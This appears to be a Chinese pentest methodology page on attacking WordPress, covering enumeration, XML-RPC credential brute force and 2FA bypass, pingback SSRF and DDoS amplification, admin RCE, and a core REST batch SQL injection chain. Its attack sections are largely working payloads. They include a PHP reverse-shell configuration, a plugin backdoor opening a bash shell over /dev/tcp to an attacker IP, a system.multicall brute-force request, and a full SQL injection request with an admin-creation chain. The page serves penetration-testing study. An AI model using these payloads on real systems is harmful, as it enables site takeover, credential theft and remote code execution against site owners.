---
attack_surface: [认证/授权绕过, 注入类, 配置缺陷]
impact: [远程代码执行, 权限提升, 身份伪造, 信息泄露, 完整性破坏, 可用性破坏]
risk_level: 严重
prerequisites:
  - WordPress 目录结构、wp-config.php 与插件/主题加载机制
  - PHP 钩子、nonce、capability 与 REST permission_callback 基础
  - SQL 注入、路径穿越与 XSS 基础
related_techniques:
  - xss-cross-site-scripting
  - sql-injection
  - csrf-cross-site-request-forgery
  - ssrf
  - file-upload
  - account-takeover
  - path-traversal
difficulty: 高级
tools:
  - curl
  - WPScan
  - Nuclei
  - Metasploit
  - wp2shell
  - WPXStrike
  - QuickPress
  - Burp Suite
---

# WordPress — 枚举、插件漏洞与核心 RCE 链

> 关联文档：[XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [SQL Injection](../../User%20input/Search/SQL%20Injection/README.md) · [CSRF](../../User%20input/Forms-WebSockets-PostMsgs/Cross%20Site%20Request%20Forgery/README.md) · [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md) · [File Upload](../../Files/File%20Upload/README.md) · [Account Takeover](../../User%20input/Bypasses/Account%20Takeover/README.md) · [Path Traversal](../../User%20input/Reflected%20Values/File%20Inclusion-Path%20Traversal/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

WordPress 是 PHP + MySQL 的内容管理系统，公开 `wp-login.php`、`xmlrpc.php`、`/wp-json/` REST API、`wp-admin/admin-ajax.php` 以及可直达的 `wp-content/plugins`、`wp-content/themes`、`wp-content/uploads` 路径，攻击面由核心、插件和主题三层叠加。典型路径是：被动或主动枚举版本、插件、主题与用户 → 用弱口令或 XML-RPC 爆破取得凭据 → 命中插件/主题的未授权 SQLi、LFI、任意文件操作、任意插件安装等漏洞，或进入后台用主题编辑器/插件上传获得 PHP 执行 → 读取 `wp-config.php`/数据库并植入 MU-plugin 持久化。本文名词：`nonce` 是绑定动作与用户上下文的 CSRF 令牌，不等于授权；`capability` 是 `current_user_can()` 检查的能力项；`wp_ajax_nopriv_` 注册的 AJAX 回调对未登录用户可达；`permission_callback` 是 REST 路由的权限回调；MU-plugin（Must-Use Plugin）是 `wp-content/mu-plugins` 下自动加载、不出现在常规插件列表中的 PHP 文件。

## 1.1 攻击面

| 攻击面 | 入口/位置 | 认证要求 | 直接后果 |
|---|---|---|---|
| 公开文件与版本信号 | `license.txt`、`readme.html`、meta generator、`?ver=`、`wp-sitemap.xml` | 无 | 版本与组件指纹；sitemap 内容面<sup>[23]</sup> |
| 用户与登录 | `/?author=N`、`/wp-json/wp/v2/users`、oEmbed embed、`wp-login.php` 报错 | 无 | 用户名枚举 |
| XML-RPC | `xmlrpc.php` 的 `system.listMethods`、`wp.getUsersBlogs`、`wp.uploadFile`、`pingback.ping` | 无；凭据爆破需字典 | 凭据爆破、2FA 绕过、SSRF/反射流量<sup>[22][25]</sup> |
| 备份与上传目录 | 备份插件归档、`wp-config.php.bak`、`wp-content/uploads/` | 无 | 配置与数据库泄露<sup>[40][41][45]</sup> |
| 插件 AJAX/REST 入口 | `admin-ajax.php?action=`、`register_rest_route()`、插件 PHP 直访 | 视插件，常无 | 未授权操作、SQLi、LFI、任意安装 |
| 后台管理 | Theme Editor、Plugin Editor、插件安装器、Customizer | 管理员或低权账户 | 写入 PHP、安装恶意插件 → RCE |
| 核心预认证链 | `POST /wp-json/batch/v1`、`wp-login.php` 解析差异、主题安装选择器 | 无；部分需管理员浏览恶意页 | SQLi、XSS → RCE、强制安装<sup>[19][32][35]</sup> |
| 文件系统与数据库 | `wp-config.php`、`wp_users`、MU-plugin 目录 | 已有代码执行或 DB 凭据 | 凭据提取、持久化<sup>[21][30][31]</sup> |

## 1.2 分类依据

按信任边界与最低权限划分，本文的技术分布在以下层次：

| 层次 | 入口 | 最低前置 | 代表技术 | 章节 |
|---|---|---|---|---|
| 被动枚举 | HTTP 响应与公开文件 | 无 | 版本、插件、主题指纹 | 0x02 |
| 主动枚举 | 站点路由与字典 | 授权与速率约束 | 用户、备份、自动化工具 | 0x03 |
| 凭据攻击 | XML-RPC、登录页 | 有效用户名/字典 | 凭据爆破、2FA 绕过 | 0x04 |
| 核心预认证链 | batch REST、登录页、主题安装器 | 版本落在区间；部分需管理员浏览 | SQLi、XSS → RCE、强制安装 | 0x06 |
| 管理员到 RCE | Theme/Plugin Editor、插件上传 | 管理员 | 写 shell、恶意插件 | 0x05 |
| 未授权插件/主题漏洞 | nopriv AJAX、REST、直访 PHP | 目标组件在受影响版本 | 认证绕过、SQLi、LFI、文件操作 | 0x07、0x08 |
| 后利用 | 数据库、MU-plugin | 代码执行或 DB 凭据 | 改密、持久化 | 0x09 |

排序原则是权限从低到高、影响从读取到执行：先枚举，再碰凭据与未授权漏洞，最后是已经拿到管理员后的通用 RCE 步骤。管理员后台 RCE 单独成章，是因为它不依赖具体插件漏洞，而是凭据到手后的通用路径；插件与主题漏洞则按「认证/授权绕过」和「注入与文件操作」分章，便于按入口检索。

## 1.3 默认角色与能力边界

| 角色 | 默认能力 |
|---|---|
| Administrator | 站点管理（最高权限角色） |
| Editor | 可发布并管理自己与其他用户的文章 |
| Author | 可发布并管理自己的文章 |
| Contributor | 可撰写并管理自己的文章，但不能发布 |
| Subscriber | 可阅读内容并管理自己的个人资料 |

以上是默认角色；插件与管理员可以修改 capability，因此授权测试应检查 capability，而不是假定角色名含义固定<sup>[24]</sup>。

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 目录结构与高价值路径

WordPress 的默认落点：

- 上传文件位于 `wp-content/uploads/年/月/`，例如 `http://10.10.10.10/wp-content/uploads/2018/08/a.txt`。
- 主题文件位于 `/wp-content/themes/`。管理员修改 PHP 模板后，可直接请求对应主题路径；例如 Twenty Twelve 的 `404.php` 通常可从 `http://10.11.1.234/wp-content/themes/twentytwelve/404.php` 访问。
- 如果站点确实安装并启用了名为 `default` 的主题，另一条可测路径是 `/wp-content/themes/default/404.php`。
- `wp-config.php` 含 WordPress 数据库凭据；配置的数据库用户可能有较高权限，但不一定是数据库 `root` 账户<sup>[21]</sup>。
- 默认登录路径：`/wp-login.php`、`/wp-login/`、`/wp-admin/`、`/wp-admin.php`、`/login/`。

### 2.1.2 核心文件清单

| 文件/目录 | 用途与侦察价值 |
|---|---|
| `index.php` | 站点入口 |
| `license.txt` | 含版本等有用信息 |
| `wp-activate.php` | 新站点建立时的邮件激活流程 |
| 登录目录（可被改名隐藏） | `/wp-admin/login.php`、`/wp-admin/wp-login.php`、`/login.php`、`/wp-login.php` |
| `xmlrpc.php` | 通过 HTTP 暴露传统 XML-RPC 接口；现代集成多用 REST API，但 XML-RPC 仍可能存在并可启用<sup>[22]</sup> |
| `wp-content/` | 插件与主题的主目录 |
| `wp-content/uploads/` | 默认媒体上传目录，配置与插件可改变其组织方式 |
| `wp-includes/` | WordPress 核心库与资源，不应被视为用户内容目录 |
| `wp-sitemap.xml` | 自 WordPress 5.5 起，核心为公开文章与其他可公开查询的内容暴露 XML sitemap 索引<sup>[23]</sup> |

`wp-config.php` 还包含数据库名、主机、用户名、密码、认证密钥与 salt、数据表前缀，并可开启调试设置，因此该文件泄露尤其敏感<sup>[21]</sup>。

### 2.1.3 版本识别

先检查 `/license.txt` 与 `/readme.html` 是否可访问。页面源码中也有多个版本信号：

- 直接 grep 页面：

```bash
curl https://victim.com/ | grep 'content="WordPress'
```

- `meta name` 中的 generator 标签：

```html
<meta name="generator" content="WordPress 5.6-beta3-49535" />
```

- CSS 资源链接中的 `?ver=`：

```html
<link rel='stylesheet' id='dashicons-css' href='https://wordpress.org/support/wp-includes/css/dashicons.min.css?ver=5.6-beta3-49535' type='text/css' media='all' />
```

- JavaScript 文件与插件路径同样会出现在页面源码中：

```html
<script src='https://wordpress.org/support/wp-content/plugins/jetpack/_inc/build/photon/photon.min.js?ver=20191001'></script>
```

- 从资源 URL 中批量提取 `?ver=`：

```bash
curl -H 'Cache-Control: no-cache, no-store' -L -ik -s https://wordpress.org/support/article/pages/ | grep http | grep -E '\?ver=' | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2

```

这些信号依赖目标未移除对应文件或标签；若页面中不存在 generator，grep 会无输出，此时需要结合 CSS/JS 资源路径与 `?ver=` 判断。

### 2.1.4 插件与主题的被动发现

从页面引用的资源路径中提取插件与主题：

```bash
curl -H 'Cache-Control: no-cache, no-store' -L -ik -s https://wordpress.org/support/article/pages/ | grep -E 'wp-content/plugins/' | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

```bash
curl -s -X GET https://wordpress.org/support/article/pages/ | grep -E 'wp-content/themes' | sed -E 's,href=|src=,THIIIIS,g' | awk -F "THIIIIS" '{print $2}' | cut -d "'" -f2
```

两条命令只覆盖当前页面实际引用的资源，且输出解析依赖 HTML 使用单引号包裹 `href`/`src`；未被页面引用的组件不会出现，需要转入主动枚举。

## 2.2 前置条件与限制

| 技术 | 前置条件 | 限制与失败场景 |
|---|---|---|
| 版本识别 | `license.txt`/`readme.html` 可访问，或页面保留 generator/`?ver=` | 对应文件或标签被移除时信号消失；缓存与 CDN 可能返回旧页面 |
| 插件/主题被动枚举 | 页面引用了对应资源 | 只覆盖被引用的组件；输出依赖引号格式，且可能重复或混入版本号 |
| 主动枚举 | 获得授权并遵守请求速率限制 | 字典与并发会制造噪声；被动检查不能证明组件不存在 |
| 用户枚举 | `?author=`、REST、oEmbed 或登录页可达 | 状态码规则受主题/插件影响；oEmbed 只暴露发过文章的用户 |
| 备份枚举 | 备份插件留下归档，或目录列表/公开链接泄露文件名 | `200` 不等于文件存在或可读，必须确认响应内容<sup>[45]</sup> |
| XML-RPC | `xmlrpc.php` 存在且未禁用 | 必须严格限速并仅在授权下测试；2FA 绕过依赖主入口启用 2FA 而 XML-RPC 未覆盖 |
| oEmbed SSRF | proxy 路由暴露给被测用户 | `wp_safe_remote_get()`、认证、nonce、allowlist 与网络控制都会影响可达性<sup>[48][49]</sup> |
| 后台 RCE | 有效管理员凭据，且文件编辑器/安装器可用 | 现代 WordPress 常禁用文件编辑；服务器需允许主题目录中的 PHP 执行 |
| 插件/主题漏洞 | 组件版本落在受影响区间，入口可达 | WAF、缓存与对象缓存可能造成假阴性 |

被动检查不会必然暴露所有已安装插件或主题；要扩大覆盖面，应从合适的字典主动枚举候选名称，并让工具遵守评估的请求速率限制。XML-RPC 测试同样应在严格限速与授权下进行。

## 2.3 插件入口与审计基线

理解插件如何暴露功能，是审计其攻击面的前提。常见入口如下，带漏洞的示例见所引研究<sup>[18]</sup>。

### 2.3.1 wp_ajax 与 wp_ajax_nopriv

插件可通过 AJAX handler 暴露服务端函数，这些回调可能存在逻辑、认证或授权缺陷。一个反复出现的错误是把持有 WordPress nonce 当作调用者有权执行动作的证明。

用于暴露函数的注册方式：

```php
add_action( 'wp_ajax_action_name', array(&$this, 'function_name'));
add_action( 'wp_ajax_nopriv_action_name', array(&$this, 'function_name'));
```

**注册 `wp_ajax_nopriv_` 钩子会使回调对未登录用户可达。**

> [!CAUTION]
> `wp_verify_nonce()` 校验的是绑定动作与用户上下文的限时 CSRF 令牌；它并**不**授权动作，也不能单纯证明用户具有某个角色。应把 nonce 校验与 `current_user_can()` 之类的 capability 检查配对使用<sup>[27]</sup>。

### 2.3.2 REST API

插件也可以通过 `register_rest_route()` 暴露函数：

```php
register_rest_route(
    $this->namespace, '/get/', array(
        'methods' => WP_REST_Server::READABLE,
        'callback' => array($this, 'getData'),
        'permission_callback' => '__return_true'
    )
);
```

`permission_callback` 是检查给定用户是否有权调用 API 方法的回调。**如果使用内置的 `__return_true`，它会直接跳过用户权限检查。**

### 2.3.3 直接访问插件 PHP

WordPress 使用 PHP，Web 服务器配置常使插件目录下的文件可被直接寻址。若插件文件在被直接请求时执行敏感工作，又没有 bootstrap WordPress 授权或拒绝直接访问，就可能把该功能暴露给未登录用户。

### 2.3.4 审计基线

审计任何 AJAX、REST 或直访入口时，至少检查三项控制：

1. **capability 检查**（例如 `current_user_can()`，或至少 `is_user_logged_in()`）。
2. **CSRF nonce**，用 `check_ajax_referer()`/`wp_verify_nonce()` 校验。
3. **严格的输入清洗/校验**。

三项缺一即可能构成未授权操作；具体案例见 0x07 与 0x08。

# 0x03 用户、备份与自动化枚举

## 3.1 用户枚举

通过遍历用户 ID 判断账号是否存在：

```bash
curl -s -I -X GET http://blog.example.com/?author=1
```

响应为 **200** 或 **30X** 时 ID 有效，为 **400** 时 ID 无效。

也可以通过 REST 与 oEmbed 获取用户信息：

```bash
curl http://blog.example.com/wp-json/wp/v2/users
```

```bash
curl http://blog.example.com/wp-json/oembed/1.0/embed?url=POST-URL
```

oEmbed 端点只暴露发表过文章的用户，并且只返回启用该功能的用户信息。另外，`/wp-json/wp/v2/pages` 可能泄露 IP 地址。

登录页也存在用户名枚举：在 `/wp-login.php` 登录时，用户名是否存在会得到不同的提示消息。

相关登录绕过手法见 [Login Bypass](../../User%20input/Bypasses/Login%20Bypass/README.md)。

## 3.2 备份与备份插件归档

备份或迁移插件可能把归档留在 Web 可服务目录中。部分插件通过直链提供归档：如果目录列表或公开链接泄露了完整文件名，受保护的插件下载路由并不能保护该文件。确认响应内容，而不是只把 `200` 状态当作暴露证据<sup>[45]</sup>。

WPScan 4.0 增加了 `bf` 来枚举备份目录；`cb` 与 `dbe` 选项分别检查配置备份与数据库导出<sup>[40][41]</sup>。通用备份文件名检查见 Web 文件备份方法论（待建）。

```bash
wpscan --url https://target.example -e cb,dbe,bf
curl -i https://target.example/wp-config.php.bak
```

对已确认的备份目录，检查其列表或插件生成的链接，只请求在授权范围内的已知归档<sup>[40][45]</sup>。

## 3.3 自动化枚举

```bash
cmsmap -s http://www.domain.com -t 2 -a "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:69.0) Gecko/20100101 Firefox/69.0"
wpscan --rua -e ap,at,tt,cb,dbe,u,m --url http://www.domain.com [--plugins-detection aggressive] --api-token <API_TOKEN> --passwords /usr/share/wordlists/external/SecLists/Passwords/probable-v2-top1575.txt # Enumerate and test authorized accounts; API quotas vary
# To test the admin account in an authorized assessment, add: -U admin
```

Nuclei 提供 WordPress workflow：先指纹识别，再运行带 `wordpress` 标签的模板。模板命中本身可能只说明版本或暴露路径，需要人工复核所选模板与结果<sup>[46]</sup>。

```bash
nuclei -u https://target.example -w workflows/wordpress-workflow.yaml
```

# 0x04 XML-RPC、pingback 与 oEmbed SSRF

## 4.1 XML-RPC 接口

### 4.1.1 机制

如果 `xmlrpc.php` 启用，其方法可能暴露口令猜测与 pingback 滥用面。例如，wpxploit（[项目页](https://github.com/relarizky/wpxploit)）可自动化若干 XML-RPC 检查。测试必须严格限速并仅在授权下进行。

### 4.1.2 怎么用

先确认接口是否活跃：向 `/xmlrpc.php` 发送 `system.listMethods`：

```html
<methodCall>
<methodName>system.listMethods</methodName>
<params></params>
</methodCall>
```

响应会列出该端点启用的方法，例如：

```xml
<methodResponse>
  <params><param><value><array><data>
    <value><string>system.multicall</string></value>
    <value><string>system.listMethods</string></value>
    <value><string>system.getCapabilities</string></value>
    <value><string>demo.addTwoNumbers</string></value>
    <value><string>demo.sayHello</string></value>
    <value><string>pingback.extensions.getPingbacks</string></value>
    <value><string>pingback.ping</string></value>
    <value><string>mt.publishPost</string></value>
    <value><string>mt.getTrackbackPings</string></value>
    <value><string>mt.supportedTextFilters</string></value>
    <value><string>mt.supportedMethods</string></value>
  </data></array></value></param></params>
</methodResponse>
```

`wp.getUserBlogs`、`wp.getCategories`、`metaWeblog.getUsersBlogs` 等方法可用于凭据爆破。找到可用方法后，可发送：

```html
<methodCall>
<methodName>wp.getUsersBlogs</methodName>
<params>
<param><value>admin</value></param>
<param><value>pass</value></param>
</params>
</methodCall>
```

凭据无效时，HTTP 状态码仍为 200，响应体内会出现 `Incorrect username or password`：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <fault>
    <value>
      <struct>
        <member>
          <name>faultCode</name>
          <value><int>403</int></value>
        </member>
        <member>
          <name>faultString</name>
          <value><string>Incorrect username or password.</string></value>
        </member>
      </struct>
    </value>
  </fault>
</methodResponse>
```

凭据有效且权限足够时，响应会返回博客信息：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <params>
    <param>
      <value>
        <array><data>
  <value><struct>
  <member><name>isAdmin</name><value><boolean>1</boolean></value></member>
  <member><name>url</name><value><string>http://18.224.212.48/wordpress/</string></value></member>
  <member><name>blogid</name><value><string>1</string></value></member>
  <member><name>blogName</name><value><string>test</string></value></member>
  <member><name>xmlrpc</name><value><string>http://18.224.212.48/wordpress/xmlrpc.php</string></value></member>
</struct></value>
</data></array>
      </value>
    </param>
  </params>
</methodResponse>
```

凭据有效且权限足够时，`wp.uploadFile` 可上传媒体，成功响应会包含生成的路径（请求示例见 [gist](https://gist.github.com/georgestephanis/5681982)）：

```html
<?xml version='1.0' encoding='utf-8'?>
<methodCall>
	<methodName>wp.uploadFile</methodName>
	<params>
		<param><value><string>1</string></value></param>
		<param><value><string>username</string></value></param>
		<param><value><string>password</string></value></param>
		<param>
			<value>
				<struct>
					<member>
						<name>name</name>
						<value><string>filename.jpg</string></value>
					</member>
					<member>
						<name>type</name>
						<value><string>mime/type</string></value>
					</member>
					<member>
						<name>bits</name>
						<value><base64><![CDATA[---base64-encoded-data---]]></base64></value>
					</member>
				</struct>
			</value>
		</param>
	</params>
</methodCall>
```

使用 `system.multicall` 可以在同一请求中尝试多组凭据，速度更快：

```xml
<?xml version="1.0"?>
<methodCall>
<methodName>system.multicall</methodName>
<params>
<param>
<value>
<array>
<data>
<value>
<struct>
<member>
<name>methodName</name>
<value>
<string>wp.getUsersBlogs</string>
</value>
</member>
<member>
<name>params</name>
<value>
<array>
<data>
<value>
<array>
<data>
<value>
<string>user1</string>
</value>
<value>
<string>password1</string>
</value>
</data>
</array>
</value>
</data>
</array>
</value>
</member>
</struct>
</value>
<value>
<struct>
<member>
<name>methodName</name>
<value>
<string>wp.getUsersBlogs</string>
</value>
</member>
<member>
<name>params</name>
<value>
<array>
<data>
<value>
<array>
<data>
<value>
<string>user2</string>
</value>
<value>
<string>password2</string>
</value>
</data>
</array>
</value>
</data>
</array>
</value>
</member>
</struct>
</value>
</data>
</array>
</value>
</param>
</params>
</methodCall>
```

**绕过 2FA**：XML-RPC 面向程序而非人类，且接口较旧，因此不支持 2FA。如果有有效凭据而主入口受 2FA 保护，可能可以借 `xmlrpc.php` 用这些凭据登录并绕过 2FA；不能执行控制台里的全部动作，但仍可能达到 RCE，Ippsec 在演示中给出了路径（[Ippsec 视频](https://www.youtube.com/watch?v=p8mIdm93mfw&t=1130s)）。2FA 的通用绕过思路见 [2FA-OTP Bypass](../../User%20input/Bypasses/2FA-OTP%20Bypass/README.md)。

### 4.1.3 条件与失败场景

- 凭据无效时状态码仍可能为 200，必须检查响应体中的 `faultString`。
- `wp.uploadFile` 需要有效凭据与足够的 capability。
- 2FA 绕过要求存在有效凭据、主入口启用 2FA，且 XML-RPC 未被 2FA 覆盖。
- `system.multicall` 会放大请求速率，测试时必须控制并发，避免触发锁定或影响可用性。

## 4.2 pingback.ping

### 4.2.1 机制

如果 `pingback.ping` 可用，它可能让 WordPress 服务器请求攻击者指定的 HTTP(S) URL。核心使用 URL 校验来降低 SSRF 风险，因此可达的 scheme、目标、重定向与响应信号随版本和配置变化；历史上该功能被用于反射流量与有限的内网探测<sup>[25]</sup>。

### 4.2.2 怎么用

```html
<methodCall>
<methodName>pingback.ping</methodName>
<params><param>
<value><string>http://<YOUR SERVER >:<port></string></value>
</param><param><value><string>http://<SOME VALID BLOG FROM THE SITE ></string>
</value></param></params>
</methodCall>
```

成功时响应类似：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<methodResponse>
  <params>
    <param>
      <value><string>Pingback from http://target/ to http://yoursite.com/and_some_valid_blog_post_url registered. Keep the web talking! :-)</string></value>
    </param>
  </params>
</methodResponse>
```

将目标指向站点自身可用于制造反射流量：

```html
<methodCall>
    <methodName>pingback.ping</methodName>
    <params>
        <param><value><string>http://target/</string></value></param>
        <param><value><string>http://yoursite.com/and_some_valid_blog_post_url</string></value></param>
    </params>
</methodCall>
```

### 4.2.3 条件与失败场景

不要把单个 `faultCode` 当作端口开放的定论。应比较受控的开放与关闭目标，并计入 URL 校验、应用错误、超时与中间层行为。上一节的 `system.multicall` 也可用于放大该方法的请求，造成 DDoS 效果。

## 4.3 oEmbed proxy SSRF

### 4.3.1 机制

在 oEmbed proxy 路由对被测用户暴露的版本与配置下，可以尝试：

`https://wordpress-site.example/wp-json/oembed/1.0/proxy?url=https://<collaborator-host>/`

现代核心通过 `wp_safe_remote_get()` 发起请求，该校验会检查 URL 与重定向以降低 SSRF 风险；认证、nonce、allowlist 与网络控制也会影响可达性<sup>[48][49]</sup>。

### 4.3.2 怎么用

请求失败时，典型响应为：

```json
{
  "code": "rest_forbidden",
  "message": "Sorry, you are not allowed to make proxied oEmbed requests.",
  "data": {
    "status": 401
  }
}
```

### 4.3.3 条件与失败场景

- 路由必须对被测用户暴露；未暴露时返回 401 或路由不存在。
- 即使路由可达，`wp_safe_remote_get()` 仍会校验目标与重定向。
- 认证、nonce、allowlist 与出网控制都可能阻断请求。
- 通用 SSRF 利用与判定见 [SSRF](../../User%20input/Reflected%20Values/SSRF/README.md)。

## 4.4 `wp-cron.php` 负载测试

### 4.4.1 机制

该文件通常位于 WordPress 根目录的 `/wp-cron.php`。WordPress 在处理页面请求时检查到期的计划事件，并可能派生一个非阻塞请求到该端点。实际工作量取决于已注册的计划钩子；重复请求本身不必然是重数据库查询，但昂贵或锁设计不佳的任务会造成可避免的负载<sup>[21]</sup>。

### 4.4.2 怎么用

对繁忙或对延迟敏感的站点，管理员可设置 `DISABLE_WP_CRON`，改由系统调度器按受控间隔触发到期事件<sup>[21]</sup>。

### 4.4.3 条件与失败场景

- 负载测试会影响可用性，只能在受控环境中进行。
- 未授权的重复请求是否产生负载，取决于站点注册的 cron 钩子与锁行为。

## 4.5 两个 SSRF 入口的对照

| 入口 | 请求形态 | 主要风险 | 关键限制 |
|---|---|---|---|
| `pingback.ping` | XML-RPC 方法，参数为 source/target URL | 反射流量、有限内网探测、DDoS 放大 | 核心 URL 校验；版本与配置差异<sup>[25]</sup> |
| `/wp-json/oembed/1.0/proxy` | REST GET，`url=` 参数 | 服务端请求伪造 | `wp_safe_remote_get()`、认证、nonce、allowlist、网络控制<sup>[48][49]</sup> |

QuickPress 会检查 `pingback.ping` 方法与 `/wp-json/oembed/1.0/proxy` 路径，并测试对应的服务端请求行为<sup>[26]</sup>。

# 0x05 后台与插件 RCE

## 5.1 Theme Editor 写 shell（Panel RCE）

### 5.1.1 机制

需要管理员凭据。进入后台 Appearance → Theme Editor → 404 Template（位于右侧），把模板内容改为 PHP shell，再通过会渲染该模板的路由触发；当 Web 服务器允许主题目录中的 PHP 直接执行时，也可直接访问该模板。示例路径为 `http://10.11.1.234/wp-content/themes/twentytwelve/404.php`。

### 5.1.2 怎么用

1. 登录 WordPress 后台，打开 **Appearance → Theme Editor**。
2. 在右侧 **Select theme to edit** 选择当前主题，点击 **404 Template (404.php)**。
3. 将模板内容替换为 PHP reverse shell；关键变量如下（其余为标准 pentestmonkey php-reverse-shell）：

```php
set_time_limit (0);
$VERSION = "1.0";
$ip = '10.11.0.41';  // CHANGE THIS
$port = 443;         // CHANGE THIS
$chunk_size = 1400;
$write_a = null;
$error_a = null;
$shell = 'uname -a; w; id; /bin/sh -i';
```

4. 保存后页面提示 `File edited successfully.`。
5. 请求被修改的模板路径触发执行；或在会加载该模板的 WordPress 路由中触发。

Metasploit 也可完成同类利用：

```bash
use exploit/unix/webapp/wp_admin_shell_upload
```

### 5.1.3 条件与失败场景

- 需要管理员凭据。
- 需要文件编辑器开启；文件编辑器可能被 `DISALLOW_FILE_EDIT` 或托管策略禁用。
- 直接访问主题 PHP 需要 Web 服务器允许在主题目录执行 PHP；否则要通过会渲染该模板的路由触发。
- 模块选项与目标版本范围需按实际环境确认。

## 5.2 Plugin RCE

### 5.2.1 上传 PHP 插件

可以把 `.php` 文件作为插件上传。先创建 PHP 后门，例如：

```php
<?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.7/4444 0>&1'") ?>
```

操作流程：

1. 进入 **Plugins → Add New**。
2. 在 **Add Plugins** 页面点击 **Upload Plugin**，选择 `shell.php`，点击 **Install Now**。页面顶部可能同时出现无法连接 WordPress.org 的错误提示。
3. 出现 **Installing Plugin from uploaded file: shell.php** 与 **Connection Information** 表单：Hostname `127.0.0.1`、FTP Username `anonymous`、FTP Password 留空、Connection Type 选 **FTP**，点击 **Proceed**。
4. 界面上可能看不到明显变化；转到 **Media**，可以看到已上传的 `magichk.php` 与 `shell.php`（列表中显示为 `shell-1.php`）。
5. 打开该附件，Permalink 形如 `http://10.10.110.100:65000/wordpress/shell.php-2/`，描述字段给出实际 URL `http://10.10.110.100:65000/wordpress/wp-content/uploads/2020/12/shell-1.php`；访问该 URL 即执行 shell。

通用文件上传手法见 [File Upload](../../Files/File%20Upload/README.md)。

### 5.2.2 编辑活跃插件（直接访问被 403）

在拥有管理员权限且文件编辑器开启时，修改**活跃**插件的 PHP 可以获得执行，即使 Apache 拒绝直接 HTTP 请求该插件文件。演示中的 Akismet 安装里，插件目录的 `.htaccess` 对 `akismet.php` 的直接访问返回 `403`；但请求一个会加载 WordPress 的路由时，活跃插件在 bootstrap 阶段仍会被加载，修改后的 PHP 便在 Web 服务器上下文中执行。应测试会加载 WordPress 的路由，而不是把直接文件 `403` 当作失败；绕过 WordPress bootstrap 的静态文件不会触发<sup>[47]</sup>。

### 5.2.3 上传并激活已知漏洞插件

该方法是安装一个已知存在漏洞的恶意插件，再通过 WordPress 仪表盘取得 Web shell：

1. **获取插件**：从 Exploit-DB 等来源取得插件，例如这里（[Exploit-DB 36374](https://www.exploit-db.com/exploits/36374)）。
2. **安装插件**：进入 `Dashboard > Plugins > Upload Plugin`，上传下载的插件 ZIP。
3. **激活插件**：安装成功后，在仪表盘中激活。
4. **利用**：以 `reflex-gallery` 为例，该插件已安装并激活后即可利用；Metasploit 提供了对应漏洞的模块，加载模块并执行命令可建立 meterpreter 会话。

这只是众多 WordPress 利用方法之一。上述步骤均在 WordPress 仪表盘中完成。未经适当授权，以这种方式利用漏洞是违法且不道德的，只能在合法场景（例如获得明确许可的渗透测试）中使用。

更详细的步骤见 [hackingarticles 教程](https://www.hackingarticles.in/wordpress-reverse-shell/)。

## 5.3 CTF 特例：单 bit 覆写

这是一个 CTF 特例，不是通用的 WordPress 攻击。在 [One-Bit-Man](https://github.com/orangetw/My-CTF-Web-Challenges#one-bit-man)中，攻击者可以翻转任意 WordPress 文件的一个 bit。翻转 `/var/www/html/wp-includes/user.php` 中的相关字节会改变密码校验条件；该题中的具体偏移 `5389` 取决于构建。

```php
    if ( ! wp_check_password( $password, $user->user_pass, $user->ID ) ) {
            return new WP_Error(
```

# 0x06 核心漏洞链

## 6.1 REST batch 路由混淆与 `WP_Query` SQL 注入

### 6.1.1 机制

在 WordPress 6.9.0–6.9.4 与 7.0.0–7.0.1 上，匿名的 `POST /wp-json/batch/v1` 端点（也可通过 `/?rest_route=/batch/v1` 到达）可被用于触达 SQL 注入；在演示的默认配置上，还可进一步创建管理员并借插件执行代码<sup>[35][37]</sup>。`WP_Query` 的 SQL sink 也影响 6.8.0–6.8.5，但这里使用的预认证 batch 路由要求 WordPress 6.9 及以上，因此不应把 6.8 范围视为暴露于完整利用链<sup>[36][37][38]</sup>。

batch 调度器把匹配到的 handler 与校验结果存放在并行数组中。一个格式错误的子请求路径会添加校验错误但不添加 handler，导致两个数组的索引错位；后续子请求于是按一个路由的 schema 校验，却由另一个路由的回调执行<sup>[35]</sup>。嵌套 batch 调用还会绕过其对 `GET` 子请求的限制：外层错位把按 posts 请求校验的 body 分派给 batch handler；内层错位把 `author_exclude` 按 posts item 路由校验，却执行 posts collection 路由<sup>[35]</sup>。在那里，`author_exclude` 会变成 `WP_Query` 的 `author__not_in`。数组元素会经过 `absint()`，但标量会原样进入 `NOT IN (...)` SQL 片段。真正的缺陷是让标量到达该 sink 的路由/schema 错位；UNION 注入是后续的提取方法<sup>[35]</sup>。

### 6.1.2 怎么用

以下嵌套请求在实验环境中演示 SQL sink。`http://:` 形式的错误路径是有意为之；payload 在 JSON POST body 中，而不是 URL 中<sup>[35]</sup>。

```http
POST /wp-json/batch/v1 HTTP/1.1
Host: target.example
Content-Type: application/json

{
  "requests": [
    {"method":"POST","path":"http://:"},
    {"method":"POST","path":"/wp/v2/posts","body":{"requests":[
      {"method":"GET","path":"http://:"},
      {"method":"DELETE","path":"/wp/v2/posts/1","body":{"author_exclude":"0) OR 1=1 -- "}},
      {"method":"GET","path":"/wp/v2/posts"}
    ]}},
    {"method":"POST","path":"/batch/v1"}
  ]
}
```

配合全行查询，`UNION` 可以返回伪造的 `wp_posts` 行，而不仅是提取值。演示的提权过程把这些行放入请求本地 post 缓存，渲染本地 embed 生成真实的 `oembed_cache` 行，再把缓存行改铸为 `customize_changeset`。父级循环修复会写入攻击者可控的 changeset 内容；其 `user_id` 临时冒充管理员身份。伪造的 post transition 在该身份下调用 `parse_request`，从而通过 REST API 创建管理员<sup>[35]</sup>。新账号随后可上传 PHP 插件，步骤与 5.2 的 Plugin RCE 相同。持久的外部对象缓存会改变全行查询路径并阻止这条特定的 `UNION`/RCE 路线，但不会修复底层缺陷<sup>[35][36]</sup>。

